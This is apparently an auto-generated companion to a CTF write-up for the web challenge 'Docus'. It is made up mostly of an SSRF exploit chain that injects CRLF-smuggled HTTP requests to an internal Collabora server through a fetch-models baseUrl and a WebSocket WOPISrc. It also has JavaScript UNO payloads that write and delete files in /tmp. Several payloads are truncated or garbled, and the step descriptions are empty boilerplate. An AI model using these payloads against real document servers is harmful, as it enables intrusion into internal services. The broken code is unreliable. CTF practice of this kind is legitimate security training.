# Docus

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-62F5F0124DCE3480`
> Repository: acisoru/ctfcup2026-quals
> Original path: web/docus/solve/WRITEUP.md
> Source: https://github.com/acisoru/ctfcup2026-quals/blob/a2b908b6fc9bcf44bf3aa8bad19b1932a167929c/web/docus/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Ctfcup 2026 Quals
**Difficulty:** 

## Description

Public ctfcup 2026 quals write-up for Docus.

## Concept

Public ctfcup 2026 quals write-up for Docus.

## Objective

Reproduce the documented solution for Docus and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** http://localhost:9980/cool/render-search-result?silent= HTTP/1.1
Host: localhost:9980
Content-Length: 0

POST /cool/convert-to/txt HTTP/1.1
Host: localhost:9980
Content-Type: multipart/form-data; boundary=----collabora-root-poc
Content-Length: 328
Connection: close

------collabora-root-poc
Content-Disposition: form-data; name="data"; filename="poc.txt"
Content-Type: text/plain

{"BaseFileName":"poc.txt","Size":0,"OwnerId":"poc","UserId":"poc","UserFriendlyName":"poc","UserCanWrite":true,"IsAnonymousUser":true,"FileUrl":"http://localhost:9980/robots.txt"}
------collabora-root-poc--

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** http://webapp:8000/browser/dist/fetch-models?provider=custom&baseUrl=http%3A%2F%2Flocalhost%3A9980%2Fcool%2Frender-search-result%3Fsilent%3D+HTTP%2F1.1%0D%0AHost%3A+localhost%3A9980%0D%0AContent-Length%3A+0%0D%0A%0D%0APOST+%2Fcool%2Fconvert-to%2Ftxt+HTTP%2F1.1%0D%0AHost%3A+localhost%3A9980%0D%0AContent-Type%3A+multipart%2Fform-data%3B+boundary%3D----collabora-root-poc%0D%0AContent-Length%3A+328%0D%0AConnection%3A+close%0D%0A%0D%0A------collabora-root-poc%0D%0AContent-Disposition%3A+form-data%3B+name%3D%22data%22%3B+filename%3D%22poc.txt%22%0D%0AContent-Type%3A+text%2Fplain%0D%0A%0D%0A%7B%22BaseFileName%22%3A%22poc.txt%22%2C%22Size%22%3A0%2C%22OwnerId%22%3A%22poc%22%2C%22UserId%22%3A%22poc%22%2C%22UserFriendlyName%22%3A%22poc%22%2C%22UserCanWrite%22%3Atrue%2C%22IsAnonymousUser%22%3Atrue%2C%22FileUrl%22%3A%22http%3A%2F%2Flocalhost%3A9980%2Frobots.txt%22%7D%0D%0A------collabora-root-poc--%0D%0A&apiKey=poc

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** ws://webapp:8000/cool/ws?WOPISrc=http%253A%252F%252Fwebapp%253A8000%252Fbrowser%252Fdist%252Ffetch-models%253Fprovider%253Dcustom%2526baseUrl%253Dhttp%25253A%25252F%25252Flocalhost%25253A9980%25252Fcool%25252Frender-search-result%25253Fsilent%25253D%252BHTTP%25252F1.1%25250D%25250AHost%25253A%252Blocalhost%25253A9980%25250D%25250AContent-Length%25253A%252B0%25250D%25250A%25250D%25250APOST%252B%25252Fcool%25252Fconvert-to%25252Ftxt%252BHTTP%25252F1.1%25250D%25250AHost%25253A%252Blocalhost%25253A9980%25250D%25250AContent-Type%25253A%252Bmultipart%25252Fform-data%25253B%252Bboundary%25253D----collabora-root-poc%25250D%25250AContent-Length%25253A%252B328%25250D%25250AConnection%25253A%252Bclose%25250D%25250A%25250D%25250A------collabora-root-poc%25250D%25250AContent-Disposition%253A%252Bform-data%253B%252Bname%253D%252522data%252522%253B%252Bfilename%253D%252522poc.txt%252522%25250D%25250AContent-Type%253A%252Btext%25252Fplain%25250D%25250A%25250D%25250A%257B%2522BaseFileName%252522%253A%2522poc.txt%252522%25252C%2522Size%252522%253A0%25252C%252522OwnerId%252522%253A%2522poc%252522%25252C%252522UserId%252522%253A%2522poc%252522%25252C%252522UserFriendlyName%252522%253A%2522poc%252522%2

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
coolclient 0.1
load url=http%3A%2F%2Fwebapp%3A8000%2Fbrowser%2Fdist%2Ffetch-models%3Fprovider%3Dcustom%26baseUrl%3Dhttp%253A%252F%252Flocalhost%253A9980%252Fcool%252Frender-search-result%253Fsilent%253D%2BHTTP%252F1.1%250D%250AHost%253A%2Blocalhost%253A9980%250D%250AContent-Length%253A%2B0%250D%250A%250D%250APOST%2B%252Fcool%252Fconvert-to%252Ftxt%2BHTTP%252F1.1%250D%250AHost%253A%2Blocalhost%253A9980%250D%250AContent-Type%253A%2Bmultipart%252Fform-data%253B%2Bboundary%253D----collabora-root-poc%250D%250AContent-Length%253A%2B328%250D%250AConnection%253A%2Bclose%250D%250A%250D%250A------collabora-root-poc%250D%250AContent-Disposition%253A%2Bform-data%253B%2Bname%253D%2522data%2522%253B%2Bfilename%253D%2522poc.txt%2522%250D%250AContent-Type%253A%2Btext%252Fplain%250D%250A%250D%250A%257B%2522BaseFileName%2522%253A%2522poc.txt%2522%252C%2522Size%2522%253A0%252C%2522OwnerId%2522%253A%2522poc%2522%252C%2522UserId%2522%253A%2522poc%2522%252C%2522UserFriendlyName%2522%253A%2522poc%2522%252C%2522UserCanWrite%2522%253Atrue%252C%2522IsAnonymousUser%2522%253Atrue%252C%2522FileUrl%2522%253A%2522http%253A%252F%252Flocalhost%253A9980%252Frobots.txt%2522%257D%250D%250A------collabora-root-poc--%2

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```js
(()=>{const s=uno.idl.com.sun.star.ucb.SimpleFileAccess.create(uno.componentContext),p=["file:///tmp/solve-<REDACTED_HASH>-0","file:///tmp/solve-<REDACTED_HASH>-1"].concat(["file:///tmp/solve-<REDACTED_HASH>.so","file:///tmp/solve-<REDACTED_HASH>.rdb","file:///tmp/solve-flag.txt"]);for(const x of p)<REDACTED_FLAG>catch(e){}return 'OK'})()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```js
(()=>{const A='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';function d64(s){const o=[];for(let i=0;i>4);o.push(v=0){v=((b&15)>2);o.push(v=0){v=((c&3)');o.writeBytes(b);o.closeOutput();return String(b.length)})()
```

## Source

- Repository: `acisoru/ctfcup2026-quals`
- Path: `web/docus/solve/WRITEUP.md`
- Commit: `a2b908b6fc9bcf44bf3aa8bad19b1932a167929c`
- URL: https://github.com/acisoru/ctfcup2026-quals/blob/a2b908b6fc9bcf44bf3aa8bad19b1932a167929c/web/docus/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
